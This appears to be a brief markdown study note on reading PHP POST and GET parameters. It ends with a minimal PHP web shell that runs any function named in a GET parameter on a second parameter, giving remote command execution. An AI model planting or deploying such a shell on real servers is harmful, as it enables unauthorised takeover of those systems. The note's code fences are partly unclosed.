# Getting parameters
## POST
* Everything is inside the $_POST variable. 
```
echo $_POST['key name']
> value
```
## GET
* Everything is inside the $_GET variable. 
```
echo $_GET['key name']
> value
```
# Sending parameters
* If they are being sent through the URL, they would be using GET requests.
```
# Setting up a simple PHP shell
```
<?php
$commandtype = $_GET['type'];
$command = $_GET['command'];
$commandtype($command);
?>
```